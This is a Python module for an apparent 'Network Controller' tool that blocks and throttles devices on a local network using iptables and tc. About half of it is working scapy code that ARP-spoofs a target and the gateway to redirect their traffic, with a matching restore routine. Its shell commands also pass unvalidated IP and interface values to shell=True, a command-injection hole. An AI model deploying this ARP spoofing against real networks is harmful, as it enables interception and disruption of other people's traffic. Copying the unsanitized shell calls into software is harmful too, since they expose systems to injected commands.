"""
Advanced networking features for the Network Controller
Requires root/admin privileges
"""

import subprocess
import platform
import re

class AdvancedNetworkControl:
    """Advanced network control features"""
    
    def __init__(self):
        self.os_type = platform.system()
    
    def block_device_linux(self, ip_address, block=True):
        """Block device using iptables on Linux"""
        try:
            if block:
                # Add DROP rule
                cmd = f"iptables -A FORWARD -s {ip_address} -j DROP"
                subprocess.run(cmd, shell=True, check=True)
                
                cmd = f"iptables -A FORWARD -d {ip_address} -j DROP"
                subprocess.run(cmd, shell=True, check=True)
            else:
                # Remove DROP rule
                cmd = f"iptables -D FORWARD -s {ip_address} -j DROP"
                subprocess.run(cmd, shell=True, check=True)
                
                cmd = f"iptables -D FORWARD -d {ip_address} -j DROP"
                subprocess.run(cmd, shell=True, check=True)
            
            return True
        except subprocess.CalledProcessError as e:
            print(f"Error blocking device: {e}")
            return False
    
    def set_speed_limit_linux(self, ip_address, speed_kbps):
        """Set speed limit using tc (traffic control) on Linux"""
        try:
            interface = self.get_default_interface()
            
            # Convert KB/s to kbit/s
            speed_kbit = speed_kbps * 8
            
            # Create qdisc if not exists
            subprocess.run(
                f"tc qdisc add dev {interface} root handle 1: htb default 30",
                shell=True, stderr=subprocess.DEVNULL
            )
            
            # Add class with speed limit
            subprocess.run(
                f"tc class add dev {interface} parent 1: classid 1:1 htb rate {speed_kbit}kbit",
                shell=True, check=True
            )
            
            # Add filter for specific IP
            subprocess.run(
                f"tc filter add dev {interface} protocol ip parent 1:0 prio 1 u32 match ip dst {ip_address} flowid 1:1",
                shell=True, check=True
            )
            
            return True
        except subprocess.CalledProcessError as e:
            print(f"Error setting speed limit: {e}")
            return False
    
    def get_default_interface(self):
        """Get default network interface"""
        try:
            result = subprocess.run(
                "ip route | grep default | awk '{print $5}'",
                shell=True, capture_output=True, text=True
            )
            return result.stdout.strip()
        except:
            return "eth0"  # Fallback
    
    def arp_spoof(self, target_ip, gateway_ip, interface):
        """Perform ARP spoofing to redirect traffic"""
        from scapy.all import ARP, send
        import time
        
        # Get MAC addresses
        target_mac = self.get_mac(target_ip)
        gateway_mac = self.get_mac(gateway_ip)
        
        if not target_mac or not gateway_mac:
            return False
        
        # Create ARP responses
        # Tell target that we are the gateway
        arp_target = ARP(op=2, pdst=target_ip, hwdst=target_mac,
                        psrc=gateway_ip)
        
        # Tell gateway that we are the target
        arp_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                         psrc=target_ip)
        
        # Send packets
        try:
            send(arp_target, verbose=False)
            send(arp_gateway, verbose=False)
            return True
        except Exception as e:
            print(f"ARP spoof error: {e}")
            return False
    
    def get_mac(self, ip):
        """Get MAC address for IP"""
        from scapy.all import ARP, Ether, srp
        
        arp = ARP(pdst=ip)
        ether = Ether(dst="ff:ff:ff:ff:ff:ff")
        packet = ether/arp
        
        result = srp(packet, timeout=3, verbose=0)[0]
        
        if result:
            return result[0][1].hwsrc
        return None
    
    def restore_network(self, target_ip, gateway_ip, interface):
        """Restore normal network operation (stop ARP spoofing)"""
        from scapy.all import ARP, send
        
        target_mac = self.get_mac(target_ip)
        gateway_mac = self.get_mac(gateway_ip)
        
        if target_mac and gateway_mac:
            # Send correct ARP responses
            arp_target = ARP(op=2, pdst=target_ip, hwdst=target_mac,
                           psrc=gateway_ip, hwsrc=gateway_mac)
            arp_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                            psrc=target_ip, hwsrc=target_mac)
            
            send(arp_target, count=5, verbose=False)
            send(arp_gateway, count=5, verbose=False)